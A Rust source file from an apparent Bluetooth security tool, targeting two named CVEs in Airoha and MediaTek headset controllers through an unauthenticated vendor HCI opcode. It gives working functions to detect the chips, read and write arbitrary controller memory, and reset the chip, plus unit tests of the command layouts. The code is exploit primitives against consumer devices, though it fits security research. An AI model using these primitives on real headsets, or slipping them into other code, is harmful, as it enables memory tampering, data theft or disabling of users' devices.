//! Airoha AR3011 / MediaTek MTK headset-SoC vendor HCI helpers.
//!
//! Targets CVE-2024-47875 (AR3011 diag write to code region) and
//! CVE-2024-21743 (MTK write-memory OOB). These controllers expose a
//! vendor-specific OGF `0x3F` (opcode `0xFC00 | OCF`) accepting memory
//! read/write and firmware-update OCFs without authentication.

#[cfg(target_os = "linux")]
use std::time::Duration;

use anyhow::{Result, anyhow};

#[cfg(target_os = "linux")]
use super::hci::{HciSocket, hci_status_name};

pub const OGF_VENDOR: u16 = 0x3F;
const OGF_SHIFT: u16 = 10;
const AIROHA_OCF_READ_MEMORY: u16 = 0x0001;
const AIROHA_OCF_WRITE_MEMORY: u16 = 0x0002;
const AIROHA_OCF_FIRMWARE_VERSION: u16 = 0x0010;
const AIROHA_OCF_CHIP_RESET: u16 = 0x0050;
/// Maximum payload bytes for `build_write_memory`: HCI command parameters
/// are capped at 255 octets and `addr(4) | len(1)` consumes 5 octets.
pub const MAX_WRITE_MEMORY_BYTES: usize = 250;

pub const AIROHA_VENDOR_OPCODE: u16 = OGF_VENDOR << OGF_SHIFT;

fn vendor_opcode(ocf: u16) -> u16 {
    AIROHA_VENDOR_OPCODE | (ocf & 0x03FF)
}

pub fn build_read_memory(addr: u32, len: u8) -> Vec<u8> {
    let mut out = Vec::with_capacity(5);
    out.extend_from_slice(&addr.to_le_bytes());
    out.push(len);
    out
}

pub fn build_write_memory(addr: u32, data: &[u8]) -> Result<Vec<u8>> {
    if data.len() > MAX_WRITE_MEMORY_BYTES {
        anyhow::bail!(
            "Airoha write-memory payload of {} bytes exceeds the {MAX_WRITE_MEMORY_BYTES}-byte HCI parameter limit",
            data.len()
        );
    }
    let len = u8::try_from(data.len())
        .map_err(|e| anyhow!("Airoha write-memory payload length conversion failed ({e})"))?;
    let mut out = Vec::with_capacity(5 + data.len());
    out.extend_from_slice(&addr.to_le_bytes());
    out.push(len);
    out.extend_from_slice(data);
    Ok(out)
}

#[cfg(target_os = "linux")]
pub struct AirohaHandle;

#[cfg(target_os = "linux")]
impl AirohaHandle {
    pub fn open(dev_id: u16) -> Result<HciSocket> {
        HciSocket::open(dev_id, super::hci::HCI_CHANNEL_USER)
    }

    pub fn detect(hci: &mut HciSocket) -> Result<bool> {
        let opcode = vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION);
        let ev = match hci.command(opcode, &[], Duration::from_secs(2)) {
            Ok(ev) => ev,
            Err(e) => {
                tracing::debug!("Airoha detect: vendor opcode not supported: {e:#}");
                return Ok(false);
            }
        };
        let ret = ev.return_params()?;
        let status = match ret.first().copied() {
            Some(s) => s,
            None => return Ok(false),
        };
        if status != 0 {
            tracing::debug!(
                "Airoha detect: HCI status 0x{status:02X} ({})",
                hci_status_name(status)
            );
            return Ok(false);
        }
        let payload = ret.get(1..).unwrap_or(&[]);
        let Some(start) = payload.iter().position(|b| *b != 0) else {
            return Ok(false);
        };
        let text = String::from_utf8_lossy(payload.get(start..).unwrap_or(&[]))
            .trim_end_matches('\0')
            .to_ascii_lowercase();
        Ok(text.contains("airoha") || text.contains("mtk") || text.contains("mediatek"))
    }

    pub fn firmware_version(hci: &mut HciSocket) -> Result<String> {
        let opcode = vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION);
        let ev = hci.command(opcode, &[], Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        let status = ret
            .first()
            .copied()
            .ok_or_else(|| anyhow!("Airoha firmware-version: empty reply"))?;
        if status != 0 {
            anyhow::bail!(
                "Airoha firmware-version: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        let payload = ret.get(1..).unwrap_or(&[]);
        let start = payload
            .iter()
            .position(|b| *b != 0)
            .ok_or_else(|| anyhow!("Airoha firmware-version: null-padded reply"))?;
        let version = String::from_utf8_lossy(payload.get(start..).unwrap_or(&[]))
            .trim_end_matches('\0')
            .to_string();
        if version.is_empty() {
            return Err(anyhow!("Airoha firmware-version: empty version string"));
        }
        Ok(version)
    }

    pub fn read_memory(hci: &mut HciSocket, addr: u32, len: u8) -> Result<Vec<u8>> {
        let opcode = vendor_opcode(AIROHA_OCF_READ_MEMORY);
        let params = build_read_memory(addr, len);
        let ev = hci.command(opcode, &params, Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        let status = ret
            .first()
            .copied()
            .ok_or_else(|| anyhow!("Airoha read-memory: empty reply"))?;
        if status != 0 {
            anyhow::bail!(
                "Airoha read-memory: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        Ok(ret.iter().skip(1).copied().collect())
    }

    pub fn write_memory(hci: &mut HciSocket, addr: u32, data: &[u8]) -> Result<()> {
        let opcode = vendor_opcode(AIROHA_OCF_WRITE_MEMORY);
        let params = build_write_memory(addr, data)?;
        let ev = hci.command(opcode, &params, Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        let status = ret
            .first()
            .copied()
            .ok_or_else(|| anyhow!("Airoha write-memory: empty reply"))?;
        if status != 0 {
            anyhow::bail!(
                "Airoha write-memory: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        Ok(())
    }

    pub fn chip_reset(hci: &mut HciSocket) -> Result<()> {
        let opcode = vendor_opcode(AIROHA_OCF_CHIP_RESET);
        let ev = hci.command(opcode, &[], Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        if let Some(status) = ret.first().copied()
            && status != 0
        {
            anyhow::bail!(
                "Airoha chip-reset: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn opcode_layout() {
        assert_eq!(vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION), 0xFC10); // audit-allow: test
        assert_eq!(vendor_opcode(AIROHA_OCF_WRITE_MEMORY), 0xFC02); // audit-allow: test
    }

    #[test]
    fn write_memory_buffer_layout() {
        let buf = build_write_memory(0x1234_5678, &[0xAA, 0xBB]).expect("build"); // audit-allow: test
        assert_eq!(buf.len(), 7); // audit-allow: test
        assert_eq!(&buf[..4], &[0x78, 0x56, 0x34, 0x12]); // audit-allow: test
        assert_eq!(buf[4], 2); // audit-allow: test
        assert_eq!(&buf[5..], &[0xAA, 0xBB]); // audit-allow: test
    }

    #[test]
    fn write_memory_rejects_an_oversized_payload() {
        let too_big = vec![0xAAu8; 251];
        assert!(build_write_memory(0x1000, &too_big).is_err()); // audit-allow: test
        // 250 fits within the 255-octet HCI command parameter ceiling (4 + 1 + 250).
        let fits = build_write_memory(0x1000, &vec![0xAAu8; 250]).expect("build"); // audit-allow: test
        assert_eq!(fits.len(), 255); // audit-allow: test
        assert_eq!(fits[4], 250); // audit-allow: test
    }

    #[test]
    fn read_memory_buffer_layout() {
        let buf = build_read_memory(0x0102_0304, 8);
        assert_eq!(&buf[..4], &[0x04, 0x03, 0x02, 0x01]); // audit-allow: test
        assert_eq!(buf[4], 8); // audit-allow: test
    }
}
